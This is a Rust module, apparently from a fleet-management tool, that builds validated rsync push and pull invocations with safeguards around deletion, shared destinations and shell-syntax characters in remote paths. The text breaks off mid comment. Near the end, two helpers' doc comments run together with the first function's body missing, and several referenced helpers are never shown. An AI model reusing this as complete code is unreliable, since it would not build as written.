//! Sync profiles: named push and pull transfers over `rsync`.
//!
//! spacedeck does not implement file transfer. `rsync` is universal, decades
//! hardened, and already installed everywhere this tool runs; re-implementing
//! its delta algorithm would be a worse version of a solved problem. What
//! spacedeck contributes is everything around it: host-set expansion, bounded
//! parallelism, a plan you can read before anything moves, and profiles that
//! live in configuration instead of in seven shell scripts whose host lists are
//! maintained by commenting lines out.
//!
//! This is the one place the "no shelling to `ssh`" rule does not apply, and
//! the exception is deliberate: `rsync` owns its connection end to end, so the
//! rule that bars spacedeck from *implementing a transport* by driving `ssh`
//! does not reach it.
//!
//! # The include/exclude idiom
//!
//! `rsync` matches filter rules in order and takes the first hit, which makes
//! "only these file types" surprisingly easy to get wrong. A bare
//! `--include='*.mp4'` transfers nothing, because the directories holding the
//! files are excluded before rsync ever descends into them. The generated
//! argument list therefore emits user excludes first (so they win outright),
//! then `--include=*/` to let recursion happen, then the include patterns, then
//! a final `--exclude=*`.

use std::collections::BTreeMap;
use std::fmt::Write as _;

use serde::{Deserialize, Serialize};

use crate::inventory::Host;

/// Which way a profile moves data.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Direction {
    /// Local to remote.
    Push,
    /// Remote to local.
    Pull,
}

impl std::fmt::Display for Direction {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(match self {
            Self::Push => "push",
            Self::Pull => "pull",
        })
    }
}

/// One `[sync.<name>]` block.
#[derive(Debug, Clone, PartialEq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct SyncProfile {
    /// Push or pull.
    pub direction: Direction,
    /// Override compression. When absent, inventory hosts tagged `lan` disable
    /// compression; other hosts and by-name endpoints retain `--compress`.
    #[serde(default)]
    pub compress: Option<bool>,
    /// Local paths to send. Push only.
    #[serde(default)]
    pub sources: Vec<String>,
    /// Destination, as `<host-set>:<remote path>`. Push only.
    #[serde(default)]
    pub to: Option<String>,
    /// Source, as `<host-set>:<remote path>`. Pull only.
    #[serde(default)]
    pub from: Option<String>,
    /// Local destination, with `{host}` to keep hosts separate. Pull only.
    #[serde(default)]
    pub into: Option<String>,
    /// Patterns to transfer, to the exclusion of everything else.
    #[serde(default)]
    pub include: Vec<String>,
    /// Patterns to skip.
    #[serde(default)]
    pub exclude: Vec<String>,
    /// Drop directories that end up empty after filtering.
    #[serde(default)]
    pub prune_empty_dirs: bool,
    /// Create missing parents of a push destination.
    ///
    /// For SSH pushes, the parent is created by a quoted `--rsync-path` wrapper
    /// in the same rsync/ssh connection. For local pushes, spacedeck prepares
    /// only the local parent before starting rsync. The final destination
    /// component remains owned by rsync, so its file-versus-directory and
    /// trailing-slash rules do not change. Pull destinations already receive
    /// the historical local parent preparation regardless of this flag.
    #[serde(default)]
    pub mkpath: bool,
    /// Remove destination files the source no longer has.
    ///
    /// Off by default, and deliberately so: `rsync --delete` is the one flag in
    /// this file that destroys data on the far side, and a profile whose
    /// `exclude` list has a typo would take the excluded files with it. A
    /// profile that opts in is saying the destination is a mirror of the source
    /// rather than a place things accumulate.
    ///
    /// Without it, deletion never reaches a target at all. That is a rollback
    /// weakness — a file removed from the dotfiles source stays on every host —
    /// and, more sharply, a forward hazard: renaming a `run_once_` provisioning
    /// wrapper leaves the old one on every machine, still inside the source
    /// directory, still hashed, so a later version bump re-runs a script that
    /// no longer exists upstream.
    ///
    /// `--plan` shows what would go. Read it: this is the flag to have read the
    /// dry run for.
    #[serde(default)]
    pub delete: bool,
    /// Integrity check to run in the destination after each transfer.
    ///
    /// An argv array like every other command. The `sha256sum` versus
    /// `shasum -a 256` spelling is a capability the probe settles, not something
    /// to assume — macOS has the second and not the first.
    ///
    /// **Pull profiles only.** The hook is a local process run in the
    /// destination directory, so a push has nowhere to run it — see
    /// [`SyncError::VerifyOnPush`], which refuses the profile rather than
    /// letting it report a verification that never happened.
    #[serde(default)]
    pub verify: Vec<String>,
    /// Extra flags handed to `rsync` verbatim.
    ///
    /// Appended after the profile's ordinary flags so they can override those
    /// settings, but before generated safety guards and the owned path operands.
    /// A standalone `--` is refused because spacedeck owns the option separator.
    #[serde(default)]
    pub rsync_args: Vec<String>,
}

/// Errors from the sync layer.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum SyncError {
    /// The named profile is not in the configuration.
    #[error("no sync profile named {name:?}{hint}; known profiles: {known}")]
    NoSuchProfile {
        /// The name that was asked for.
        name: String,
        /// ` (did you mean pull-logs?)`, or empty when nothing is close enough.
        hint: String,
        /// Comma-separated list of names that would have worked.
        known: String,
    },
    /// A profile is missing a key its direction requires.
    #[error("sync profile {name:?} is a {direction} but has no {missing}")]
    Incomplete {
        /// The profile.
        name: String,
        /// Its direction.
        direction: Direction,
        /// The key that is absent.
        missing: &'static str,
    },
    /// A remote endpoint is not `<host-set>:<path>`.
    #[error("sync profile {name:?}: {field} = {value:?} is not <host-set>:<path>")]
    MalformedEndpoint {
        /// The profile.
        name: String,
        /// Which key.
        field: &'static str,
        /// What it said.
        value: String,
    },
    /// A pull profile's `into` uses a variable that does not exist.
    #[error(
        "sync profile {name:?}: into = {value:?} uses {{{variable}}}, which is not a variable here (only {{host}} is)"
    )]
    UnknownVariable {
        /// The profile.
        name: String,
        /// What it said.
        value: String,
        /// The offending name.
        variable: String,
    },
    /// A push profile set `verify`, which only a pull can run.
    ///
    /// The hook runs as a local process in the destination directory, and a
    /// push's destination is on another machine. Running it here would check
    /// the *source*; running it there would mean executing a command on the
    /// target, which is a different verb with a different blast radius and a
    /// different answer for a host tagged `no-exec`.
    ///
    /// Refused rather than skipped. Silently ignoring the key gives an operator
    /// a profile that reports every transfer verified and verifies nothing,
    /// which is worse than the check being unavailable.
    #[error(
        "sync profile {name:?} is a push and sets verify, which runs as a local process in the destination — and a push's destination is on another machine; run the check as a separate `submit`, or drop the key"
    )]
    VerifyOnPush {
        /// The profile.
        name: String,
    },
    /// A pull sets `delete` into a directory every host shares.
    ///
    /// `{host}` is what keeps a fleet-wide pull from having ten hosts overwrite
    /// each other. With `delete` on and without it, they do worse than
    /// overwrite: each host in turn removes everything the previous ones
    /// brought, and the profile ends having collected one host's files and
    /// destroyed the rest. Refused, because there is no reading of that
    /// configuration under which it is what someone meant.
    #[error(
        "sync profile {name:?} pulls into {into:?} with delete = true, and that path is the same for every host — each host would delete the files the previous one just fetched. Put {{host}} in `into`, or drop `delete`"
    )]
    DeleteIntoSharedPath {
        /// The profile.
        name: String,
        /// The destination template, as written.
        into: String,
    },
    /// A one-off `fetch` would land several hosts in one directory.
    ///
    /// A written profile may pull many hosts into one path: an operator who
    /// typed that block chose it, and there are trees where the files are
    /// disjoint and accumulating them is the point. A `fetch` is typed once, at
    /// a prompt, about a directory whose contents nobody has looked at yet —
    /// and the shape it is used for is `~/runs` from every host, where the file
    /// names are identical on every one of them. The last host would win and
    /// nothing would say so.
    ///
    /// Refused rather than serialised, because "which host did this come
    /// from" is not a question the result can answer afterwards.
    #[error(
        "fetching from {hosts} hosts into {into:?} would put them all in one directory, and files with the same name would overwrite each other; put {{host}} in the destination"
    )]
    FetchIntoSharedPath {
        /// The destination, as typed.
        into: String,
        /// How many hosts the set matched.
        hosts: usize,
    },
    /// A remote path contains a character the remote shell would read as
    /// syntax.
    ///
    /// `rsync` hands the remote path to a shell on the far side — that is how
    /// `~` expands — so a path containing `;`, `$(…)` or a backtick is a
    /// command on a machine the operator reached with an SSH key.
    #[error(
        "sync profile {name:?}: the remote path {path:?} contains {character:?}, which the remote shell would read as syntax rather than as part of a path"
    )]
    UnsafeRemotePath {
        /// The profile.
        name: String,
        /// The path as written.
        path: String,
        /// The first character that made it unsafe.
        character: char,
    },
    /// `mkpath` cannot safely prepare a named-user tilde path.
    #[error(
        "sync profile {name:?}: mkpath cannot create named-user remote path {path:?}; use ~ or ~/..."
    )]
    MkpathNamedUserTilde {
        /// The profile.
        name: String,
        /// The path as written.
        path: String,
    },
    /// `rsync_args` attempted to replace the destination-parent guard.
    #[error(
        "sync profile {name:?}: mkpath cannot be combined with an rsync-path override in rsync_args"
    )]
    MkpathRsyncPathOverride {
        /// The profile.
        name: String,
    },
    /// `rsync_args` attempted to take ownership of the option terminator.
    #[error("sync profile {name:?}: rsync_args cannot contain the standalone option terminator --")]
    RsyncArgsOptionTerminator {
        /// The profile name.
        name: String,
    },
    /// The shared parent-wrapper renderer rejected a destination.
    #[error("sync profile {name:?}: cannot prepare mkpath destination {path:?}: {reason}")]
    MkpathInvalidDestination {
        /// The profile.
        name: String,
        /// The path as written.
        path: String,
        /// The renderer's reason.
        reason: String,
    },
    /// A local transfer path is empty, unsafe, or cannot be resolved locally.
    #[error("sync profile {name:?}: local path {path:?} is invalid: {reason}")]
    LocalPathInvalid {
        /// The profile.
        name: String,
        /// The path as written or expanded.
        path: String,
        /// Why the path cannot be used by a local rsync.
        reason: String,
    },
    /// A local transfer would let `delete` remove its source tree.
    #[error(
        "sync profile {name:?}: local source {source_path:?} overlaps destination {destination:?} with delete = true"
    )]
    LocalPathOverlap {
        /// The profile.
        name: String,
        /// The source path that overlaps.
        source_path: String,
        /// The destination path that overlaps.
        destination: String,
    },
    /// Existing local ancestors could not be resolved safely.
    #[error("sync profile {name:?}: local path {path:?} could not be resolved: {reason}")]
    LocalPathResolution {
        /// The profile.
        name: String,
        /// The path that could not be resolved.
        path: String,
        /// The operating-system or symlink failure.
        reason: String,
    },
    /// `rsync` itself could not be started.
    #[error("could not run rsync: {message}")]
    NotRunnable {
        /// The operating system's message.
        message: String,
    },
    /// The local destination for a pull could not be prepared.
    ///
    /// This is reported before `rsync` starts. Otherwise an inaccessible
    /// parent is misreported as a generic transfer failure, which leaves the
    /// operator guessing whether the remote host, `rsync`, or the local
    /// filesystem was at fault.
    #[error(
        "could not create local sync destination {path:?}: {message}; create the parent directory first or check its permissions"
    )]
    DestinationCreate {
        /// The destination path that could not be created.
        path: String,
        /// The operating system's message.
        message: String,
    },
    /// A process command was empty and therefore could not be started.
    #[error("could not run {command}: command argv is empty")]
    EmptyCommand {
        /// The operation that supplied the command.
        command: &'static str,
    },
    /// A running local process was cancelled and reaped.
    ///
    /// The local `rsync` process is owned by this operation and is killed and
    /// waited for before this error is returned. A remote `ssh`/`rsync`
    /// descendant may nevertheless have outlived it, so that fact remains
    /// explicit rather than being inferred from the local wait.
    #[error("sync cancelled (remote state unknown: {remote_state_unknown})")]
    Cancelled {
        /// Whether the remote side may still be running.
        remote_state_unknown: bool,
    },
    /// The watch callback failed.
    ///
    /// A callback is part of the watch's operation, so swallowing its error and
    /// continuing to report a healthy watch would turn a failed transfer into
    /// a successful one.
    #[error("sync watch callback failed: {message}")]
    CallbackFailed {
        /// The callback's typed error text.
        message: String,
    },
}

impl SyncError {
    /// Whether cancellation leaves the remote transfer state unconfirmed.
    #[must_use]
    pub fn remote_state_unknown(&self) -> bool {
        matches!(
            self,
            Self::Cancelled {
                remote_state_unknown: true
            }
        )
    }
}

/// A remote endpoint, split into the host set and the path on those hosts.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Endpoint {
    /// The host-set expression.
    pub host_set: String,
    /// The path on each host.
    pub path: String,
}

impl Endpoint {
    /// Splits `<host-set>:<path>`.
    ///
    /// The split is on the *first* colon, and that direction is load-bearing.
    /// A host-set expression is colon-free by construction — names, rangesets,
    /// groups, tags and the union and exclusion operators use none — while a
    /// path routinely has several: `~/runs/2026-01-01T00:00:00` is the shape
    /// every timestamped run directory in the reference fleet takes. Splitting
    /// on the last colon put most of the path into the host set and left `00`
    /// as the destination.
    fn parse(name: &str, field: &'static str, raw: &str) -> Result<Self, SyncError> {
        let (host_set, path) = raw
            .split_once(':')
            .ok_or_else(|| SyncError::MalformedEndpoint {
                name: name.to_owned(),
                field,
                value: raw.to_owned(),
            })?;
        if host_set.is_empty() || path.is_empty() {
            return Err(SyncError::MalformedEndpoint {
                name: name.to_owned(),
                field,
                value: raw.to_owned(),
            });
        }
        Ok(Self {
            host_set: host_set.to_owned(),
            path: path.to_owned(),
        })
    }
}

/// One host's share of a profile: the exact `rsync` invocation, ready to run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Transfer {
    /// Inventory name of the host.
    pub host: String,
    /// The full argv, normally with `rsync` at index zero. Workflow faces may
    /// replace that executable with a target-owned guard wrapper before run.
    pub argv: Vec<String>,
    /// Where the bytes land — a local directory for a pull, a remote one for a
    /// push.
    pub destination: String,
    /// Whether `destination` is on the target rather than on this machine.
    pub destination_is_remote: bool,
    /// The effective profile creation mode, retained for approval bindings.
    ///
    /// A dry-run transfer still carries the requested mode for previews, even
    /// though its argv deliberately has no creation wrapper.
    pub mkpath: bool,
    /// Local execution metadata, omitted for SSH transfers and public plans.
    pub local: Option<LocalTransfer>,
}

/// Private execution metadata for a local transfer.
///
/// The effective paths are captured at planning time and checked again before
/// rsync starts. This prevents a symlink or source tree change after approval
/// from bypassing the overlap rule used while planning.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LocalTransfer {
    /// The profile name for typed revalidation errors.
    pub profile: String,
    /// Push or pull.
    pub direction: Direction,
    /// Expanded local source paths.
    pub sources: Vec<String>,
    /// Whether deletion is enabled for this transfer.
    pub delete: bool,
    /// Whether an enclosing workflow guard owns destination-parent creation.
    ///
    /// A guarded workflow copy must perform `mkdir -p` only after the target
    /// lease has been checked. The normal local pull path keeps this false so
    /// the sync executor can prepare its destination before rsync.
    pub parent_guarded: bool,
}

impl Transfer {
    /// Marks local destination-parent preparation as owned by the argv guard.
    ///
    /// Workflow faces use this after wrapping rsync in the target-owned guard;
    /// the executor must not create a parent before that guard validates the
    /// lease and stage.
    pub fn mark_local_parent_guarded(&mut self) {
        if let Some(local) = &mut self.local {
            local.parent_guarded = true;
        }
    }
}

impl SyncProfile {
    /// A one-off push: `spacedeck copy <set> <src>... <dest>`.
    ///
    /// The same type a `[sync.<name>]` block parses into, built in memory. That
    /// is the whole design: a one-off transfer goes through the same
    /// validation, the same `rsync` argument construction, the same fan-out and
    /// the same audit record as a profile, so there is one transfer
    /// implementation and not two that drift.
    #[must_use]
    pub fn copy(host_set: &str, sources: Vec<String>, destination: &str) -> Self {
        Self {
            direction: Direction::Push,
            compress: None,
            sources,
            to: Some(format!("{host_set}:{destination}")),
            from: None,
            into: None,
            include: Vec::new(),
            exclude: Vec::new(),
            prune_empty_dirs: false,
            mkpath: false,
            // Never on a one-off. `delete` removes files on the far side, and
            // a command typed once at a prompt is not where that belongs; a
            // profile is a considered document and can say so.
            delete: false,
            verify: Vec::new(),
            rsync_args: Vec::new(),
        }
    }

    /// A one-off pull: `spacedeck fetch <set> <remote> <into>`.
    #[must_use]
    pub fn fetch(host_set: &str, remote: &str, into: &str) -> Self {
        Self {
            direction: Direction::Pull,
            compress: None,
            sources: Vec::new(),
            to: None,
            from: Some(format!("{host_set}:{remote}")),
            into: Some(into.to_owned()),
            include: Vec::new(),
            exclude: Vec::new(),
            prune_empty_dirs: false,
            mkpath: false,
            delete: false,
            verify: Vec::new(),
            rsync_args: Vec::new(),
        }
    }

    /// Refuses a one-off pull that would land several hosts in one directory.
    ///
    /// Separate from [`Self::validate`] because it needs the host count, which
    /// is an inventory question, and because it is a rule about `fetch` rather
    /// than about pull profiles in general.
    ///
    /// # Errors
    ///
    /// [`SyncError::FetchIntoSharedPath`].
    pub fn check_one_destination_per_host(&self, hosts: usize) -> Result<(), SyncError> {
        if self.direction != Direction::Pull || hosts < 2 {
            return Ok(());
        }
        let into = self.into.as_deref().unwrap_or_default();
        if into.contains("{host}") {
            return Ok(());
        }
        Err(SyncError::FetchIntoSharedPath {
            into: into.to_owned(),
            hosts,
        })
    }

    /// The host-set expression this profile operates on.
    ///
    /// # Errors
    ///
    /// [`SyncError::Incomplete`] or [`SyncError::MalformedEndpoint`].
    pub fn host_set(&self, name: &str) -> Result<String, SyncError> {
        Ok(self.endpoint(name)?.host_set)
    }

    fn endpoint(&self, name: &str) -> Result<Endpoint, SyncError> {
        match self.direction {
            Direction::Push => {
                let raw = self.to.as_ref().ok_or_else(|| SyncError::Incomplete {
                    name: name.to_owned(),
                    direction: self.direction,
                    missing: "to",
                })?;
                Endpoint::parse(name, "to", raw)
            }
            Direction::Pull => {
                let raw = self.from.as_ref().ok_or_else(|| SyncError::Incomplete {
                    name: name.to_owned(),
                    direction: self.direction,
                    missing: "from",
                })?;
                Endpoint::parse(name, "from", raw)
            }
        }
    }

    /// Checks everything that can be checked without an inventory.
    ///
    /// # Errors
    ///
    /// Any of the schema-level [`SyncError`] variants.
    pub fn validate(&self, name: &str) -> Result<(), SyncError> {
        self.checked_endpoint(name).map(|_| ())
    }

    /// [`Self::validate`], keeping the endpoint it had to parse to do it.
    ///
    /// `transfer` needs both the checks and the endpoint, and asking for them
    /// separately meant parsing the endpoint twice for every host in the
    /// fan-out — the second time to get back exactly what the first had just
    /// thrown away.
    fn checked_endpoint(&self, name: &str) -> Result<Endpoint, SyncError> {
        let endpoint = self.endpoint(name)?;
        self.checked_endpoint_fields(name, endpoint)
    }

    /// Checks the endpoint rules that apply after an SSH backend is selected.
    fn checked_remote_endpoint(&self, name: &str) -> Result<Endpoint, SyncError> {
        let endpoint = self.checked_endpoint(name)?;
        if self.mkpath && is_named_user_tilde(&endpoint.path) {
            return Err(SyncError::MkpathNamedUserTilde {
                name: name.to_owned(),
                path: endpoint.path.clone(),
            });
        }
        // `@h::module` splits into `@h` and `:module`, and the remote spec
        // built from it is `addr::module` — rsync's daemon syntax, which is a
        // TCP connection to port 873 (or, with `-e`, a daemon spawned over the
        // remote shell), never the SSH path transfer the profile describes.
        // The endpoint split stays on the first colon, which every timestamped
        // path relies on; only the colon rsync itself reads as syntax is
        // refused. Reported as an unsafe remote path because that is what it
        // is to the operator: the far side reads the character as syntax
        // rather than as part of a path. A local endpoint never reaches this
        // spec — `local_path` already refuses a relative path with a colon.
        if endpoint.path.starts_with(':') {
            return Err(SyncError::UnsafeRemotePath {
                name: name.to_owned(),
                path: endpoint.path.clone(),
                character: ':',
            });
        }
        if let Some(character) = unsafe_remote_character(&endpoint.path) {
            return Err(SyncError::UnsafeRemotePath {
                name: name.to_owned(),
                path: endpoint.path.clone(),
                character,
            });
        }
        Ok(endpoint)
    }

    fn checked_local_endpoint(&self, name: &str) -> Result<Endpoint, SyncError> {
        let endpoint = self.endpoint(name)?;
        self.checked_endpoint_fields(name, endpoint)
    }

    fn checked_endpoint_fields(
        &self,
        name: &str,
        endpoint: Endpoint,
    ) -> Result<Endpoint, SyncError> {
        if self.mkpath && has_rsync_path_override(&self.rsync_args) {
            return Err(SyncError::MkpathRsyncPathOverride {
                name: name.to_owned(),
            });
        }
        if has_rsync_option_terminator(&self.rsync_args) {
            return Err(SyncError::RsyncArgsOptionTerminator {
                name: name.to_owned(),
            });
        }
        match self.direction {
            Direction::Push => {
                if self.sources.is_empty() {
                    return Err(SyncError::Incomplete {
                        name: name.to_owned(),
                        direction: self.direction,
                        missing: "sources",
                    });
                }
                if !self.verify.is_empty() {
                    return Err(SyncError::VerifyOnPush {
                        name: name.to_owned(),
                    });
                }
            }
            Direction::Pull => {
                let into = self.into.as_ref().ok_or_else(|| SyncError::Incomplete {
                    name: name.to_owned(),
                    direction: self.direction,
                    missing: "into",
                })?;
                // `{host}` is the only variable, and it is the one that keeps a
                // fleet-wide pull from having ten hosts overwrite each other in
                // the same directory. A typo in it is worth refusing.
                if let Some(unknown) = unknown_variable(into) {
                    return Err(SyncError::UnknownVariable {
                        name: name.to_owned(),
                        value: into.clone(),
                        variable: unknown,
                    });
                }
                if self.effective_delete() && !into.contains("{host}") {
                    return Err(SyncError::DeleteIntoSharedPath {
                        name: name.to_owned(),
                        into: into.clone(),
                    });
                }
            }
        }
        Ok(endpoint)
    }

    /// Builds the transfer for one host.
    ///
    /// `addr` is used verbatim as `rsync`'s remote spelling. That is
    /// deliberate: `rsync` runs the system `ssh`, which reads `~/.ssh/config`,
    /// and that file is authoritative for *how* to connect. Prefixing a
    /// user here would override an alias's own `User` and break exactly the
    /// hosts that were configured most carefully. The one exception is an
    /// IPv6 literal, which is bracketed so rsync does not split `host:path`
    /// at the address's first colon.
    ///
    /// # Errors
    ///
    /// Structural validation plus the SSH-specific remote path checks.
    pub fn transfer(
        &self,
        name: &str,
        host: &str,
        addr: &str,
        dry_run: bool,
    ) -> Result<Transfer, SyncError> {
        let endpoint = self.checked_remote_endpoint(name)?;
        self.remote_transfer(name, host, addr, &endpoint, dry_run, true)
    }

    /// Builds one transfer using the inventory host's selected backend.
    ///
    /// SSH hosts use [`Self::transfer`] options with the inventory LAN
    /// compression default. A `local = true`
    /// host never uses its compatibility `addr` projection: both endpoint
    /// sides are passed as direct local filesystem paths to rsync.
    ///
    /// # Errors
    ///
    /// Returns the profile validation, local path, overlap, or parent-wrapper
    /// errors that apply to the selected backend.
    pub fn transfer_for_host(
        &self,
        name: &str,
        host: &Host,
        dry_run: bool,
    ) -> Result<Transfer, SyncError> {
        if host.local {
            let endpoint = self.checked_local_endpoint(name)?;
            self.local_transfer(name, host, &endpoint, dry_run)
        } else {
            let endpoint = self.checked_remote_endpoint(name)?;
            self.remote_transfer(
                name,
                &host.name,
                &host.addr,
                &endpoint,
                dry_run,
                !host.tags.iter().any(|tag| tag == "lan"),
            )
        }
    }

    fn remote_transfer(
        &self,
        name: &str,
        host: &str,
        addr: &str,
        endpoint: &Endpoint,
        dry_run: bool,
        compress: bool,
    ) -> Result<Transfer, SyncError> {
        let mut argv = self.rsync_argv(dry_run, compress);
        if self.mkpath && self.direction == Direction::Push && !is_dry_run(&argv) {
            let rsync_path = crate::workflow::rsync_path_for_directory_command(&endpoint.path)
                .map_err(|error| SyncError::MkpathInvalidDestination {
                    name: name.to_owned(),
                    path: endpoint.path.clone(),
                    reason: error.to_string(),
                })?;
            // Keep the generated guard after profile options. The conflicting
            // option is refused above, and placing the effective value last
            // makes that invariant obvious in the argv consumed by rsync.
            argv.push(format!("--rsync-path={rsync_path}"));
        }
        // Everything after this is a path or a `host:path`, never an option.
        // The inventory already refuses an address that begins with a dash
        // (`InventoryError::OptionLikeAddress`), and a source path is the
        // operator's own text; `--` is what makes both true at the argv rather
        // than only at the file that supplied them.
        argv.push("--".to_owned());

        let remote = format!("{}:{}", bracket_ipv6(addr), endpoint.path);
        let (destination, destination_is_remote) = match self.direction {
            Direction::Push => {
                argv.extend(self.sources.iter().map(|source| expand_home(source)));
                argv.push(remote);
                (endpoint.path.clone(), true)
            }
            Direction::Pull => {
                argv.push(remote);
                let into = self
                    .into
                    .as_ref()
                    .map(|template| expand_home(&template.replace("{host}", host)))
                    .unwrap_or_default();
                argv.push(into.clone());
                (into, false)
            }
        };

        Ok(Transfer {
            host: host.to_owned(),
            argv,
            destination,
            destination_is_remote,
            mkpath: self.mkpath,
            local: None,
        })
    }

    fn local_transfer(
        &self,
        name: &str,
        host: &Host,
        endpoint: &Endpoint,
        dry_run: bool,
    ) -> Result<Transfer, SyncError> {
        let (sources, destination) = match self.direction {
            Direction::Push => {
                let sources = self
                    .sources
                    .iter()
                    .map(|source| local_path(name, source))
                    .collect::<Result<Vec<_>, _>>()?;
                let destination = local_path(name, &endpoint.path)?;
                (sources, destination)
            }
            Direction::Pull => {
                let source = local_path(name, &endpoint.path)?;
                let into = self
                    .into
                    .as_ref()
                    .map(|template| template.replace("{host}", &host.name))
                    .unwrap_or_default();
                let destination = local_path(name, &into)?;
                (vec![source], destination)
            }
        };
        validate_local_transfer(name, &sources, &destination, self.effective_delete())?;

        let mut argv = self.rsync_argv(dry_run, !host.tags.iter().any(|tag| tag == "lan"));
        argv.push("--".to_owned());
        match self.direction {
            Direction::Push => {
                argv.extend(sources.iter().cloned());
                argv.push(destination.clone());
            }
            Direction::Pull => {
                argv.push(sources[0].clone());
                argv.push(destination.clone());
            }
        }
        Ok(Transfer {
            host: host.name.clone(),
            argv,
            destination,
            destination_is_remote: false,
            mkpath: self.mkpath,
            local: Some(LocalTransfer {
                profile: name.to_owned(),
                direction: self.direction,
                sources,
                delete: self.effective_delete(),
                parent_guarded: false,
            }),
        })
    }

    fn rsync_argv(&self, dry_run: bool, compress: bool) -> Vec<String> {
        let mut argv = vec!["rsync".to_owned(), "-a".to_owned()];
        if self.compress.unwrap_or(compress) {
            argv.push("--compress".to_owned());
        }
        // Partial transfers are the norm on a fleet link that drops, and
        // resuming beats restarting a checkpoint directory from zero.
        argv.push("--partial".to_owned());
        argv.push("--human-readable".to_owned());
        argv.push("--stats".to_owned());
        if dry_run {
            argv.push("--dry-run".to_owned());
        }
        if self.prune_empty_dirs || !self.include.is_empty() {
            // Required by the include idiom below: without it, `--include=*/`
            // recreates the whole directory tree even where nothing matched.
            argv.push("--prune-empty-dirs".to_owned());
        }
        if self.delete {
            // `--delete-after`, not the default `--delete-during`: a transfer
            // that dies partway through has then already sent everything it was
            // going to send, so the destination is never left both missing the
            // new file and missing the old one. It costs one more pass over the
            // file list and buys the failure mode being additive.
            argv.push("--delete-after".to_owned());
            // Deletions are the reason someone turns this on, so they are
            // reported rather than counted: a `--plan` that says "sent 0 files"
            // while silently planning to remove forty is the dry run failing at
            // its only job.
            argv.push("--itemize-changes".to_owned());
        }
        // Excludes first, so a user exclusion beats an inclusion rather than
        // losing to it — rsync takes the first matching rule.
        for pattern in &self.exclude {
            argv.push(format!("--exclude={pattern}"));
        }
        if !self.include.is_empty() {
            argv.push("--include=*/".to_owned());
            for pattern in &self.include {
                argv.push(format!("--include={pattern}"));
            }
            argv.push("--exclude=*".to_owned());
        }
        argv.extend(self.rsync_args.iter().cloned());
        argv
    }

    fn effective_delete(&self) -> bool {
        self.delete || has_rsync_delete_option(&self.rsync_args)
    }

    /// Formats the safe human-readable part of a sync approval.
    ///
    /// The transfer list is built by [`Self::transfer`], so the paths here are
    /// the concrete argv suffix the execution phase will use, including local
    /// home expansion and IPv6 spelling. The option portion of argv is kept
    /// out of this summary because arbitrary `rsync_args` may contain private
    /// values. Their count and possible effect remain explicit for review.
    #[must_use]
    pub fn plan_summary(&self, name: &str, transfers: &[Transfer]) -> String {
        let delete = if self.delete { "on" } else { "off" };
        let verify = if self.verify.is_empty() { "off" } else { "on" };
        let mkpath = if self.mkpath { "on" } else { "off" };
        let direction = self.direction.to_string();
        let mut summary = format!(
            "sync profile {name:?} ({direction}) across {} host(s); configured delete={delete}, configured verify={verify}, configured mkpath={mkpath}:",
            transfers.len()
        );
        if !self.rsync_args.is_empty() {
            let _ = write!(
                summary,
                " Additional rsync options configured: {} (not shown; may alter transfer behavior).",
                self.rsync_args.len()
            );
        }

        for transfer in transfers {
            let _ = write!(summary, "\n  {}: {direction} ", transfer.host);
            if let Some((sources, destination)) = self.plan_paths(transfer) {
                let _ = write!(summary, "{sources} -> {destination}");
            } else {
                // This is unreachable for a transfer returned by `transfer`,
                // but a safe marker is preferable to exposing arbitrary argv
                // if a caller hands the formatter a malformed fixture.
                summary.push_str("(path construction unavailable)");
            }
        }
        summary
    }

    /// Extracts only the final path arguments from a transfer argv.
    ///
    /// `rsync_args` is allowed to contain `--`, so locating the separator by
    /// searching argv would mistake an operator option for the final path
    /// boundary. The direction and source count give the suffix length
    /// exactly.
    fn plan_paths(&self, transfer: &Transfer) -> Option<(String, String)> {
        let path_count = match self.direction {
            Direction::Push => self.sources.len().checked_add(1)?,
            Direction::Pull => 2,
        };
        if transfer.argv.len() < path_count {
            return None;
        }
        let start = transfer.argv.len() - path_count;
        let paths = &transfer.argv[start..];
        match self.direction {
            Direction::Push => {
                let destination = paths.last()?;
                let sources = paths[..paths.len() - 1]
                    .iter()
                    .map(|path| format!("{path:?}"))
                    .collect::<Vec<_>>()
                    .join(", ");
                Some((format!("[{sources}]"), format!("{destination:?}")))
            }
            Direction::Pull => Some((
                format!("{source:?}", source = paths.first()?),
                format!("{destination:?}", destination = paths.get(1)?),
            )),
        }
    }
}

/// A host name or address with any IPv6 brackets removed.
///
/// The inventory accepts `[2001:db8::1]` as an address; the dial, the
/// `known_hosts` lookup and a bastion's `direct-tcpip` request all want the
/// literal itself.
pub(crate) fn strip_brackets(hostname: &str) -> &str {
    hostname
        .strip_prefix('[')
        .and_then(|v| v.strip_suffix(']'))
        .unwrap_or(hostname)
}

/// A host spelled so that a `:` after it is read as a separator, not as one
/// more hextet: an IPv6 literal gets exactly one pair of brackets, with any
/// `%zone` inside them; anything else is returned as written.
///
/// The one rule for every place that follows a host with a colon — an
/// `ssh-keygen -R "[host]:port"` hint, a `host:port` in a message, and the
/// `host:path` rsync reads. It lives here rather than in `ssh`
/// because this module is compiled on every target and `ssh` is not. rsync strips its own brackets before the
/// spelling reaches `ssh`, so the zone travels inside them.
pub(crate) fn bracket_ipv6(hostname: &str) -> String {
    let host = strip_brackets(hostname);
    if host.contains(':') {
        format!("[{host}]")
    } else {
        host.to_owned()
    }
}

/// Expands a leading `~` in a path on *this* machine.
///
/// Nothing else will. `edge:~/ws_code` works because the remote shell that
/// rsync starts on `edge` expands it, and a local path never meets a shell at
/// all — spacedeck spawns `rsync` directly rather than through one. So
/// `sources = ["~/ws/code/project"]` reached rsync verbatim and was resolved
/// against rsync's own working directory: a push died with
/// `change_dir "<cwd>/~/ws/code" failed`, and from `$HOME` it would have died
/// too, because `$HOME/~/ws/code` does not exist either. The pull side was
/// worse than a failure — `into = "~/logs/{host}"` had the destination created
/// for it, so the transfer succeeded into a directory literally named `~`.
///
/// `~otheruser` is left alone: resolving another account's home means reading
/// the password database, and guessing `/home/<name>` is the kind of answer
/// that is right until it is quietly wrong.
/// The first character of a remote path that the remote shell would read as
/// syntax, if there is one.
///
/// `rsync` hands a remote path to a shell on the far side: that is how `~`
